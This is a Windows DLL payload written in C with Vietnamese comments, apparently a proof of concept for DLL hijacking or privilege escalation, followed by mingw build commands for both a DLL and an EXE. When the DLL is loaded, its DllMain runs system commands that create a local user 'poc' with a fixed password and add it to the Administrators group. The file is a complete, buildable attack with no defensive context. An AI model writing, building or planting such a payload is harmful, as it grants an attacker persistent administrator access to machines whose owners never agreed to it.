Tạo file synccore.c 
#include <stdlib.h>
#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) 
{
    int i;
    
    switch (ul_reason_for_call) 
    {
        case DLL_PROCESS_ATTACH:
            // Khởi tạo tiến trình nạp DLL
            i = system("net user poc password123! /add");
            i = system("net localgroup administrators poc /add");
            break;

        case DLL_THREAD_ATTACH:
            // Tiến trình tạo một thread mới
            break;

        case DLL_THREAD_DETACH:
            // Thread thoát bình thường
            break;

        case DLL_PROCESS_DETACH:
            // Tiến trình giải phóng DLL
            break;
    }
    
    return TRUE;
}

#Build: x86_64-w64-mingw32-gcc synccore.c --shared -o synccore.dll
#Build: x86_64-w64-mingw32-gcc synccore.c  -o synccore.exe -mwindows
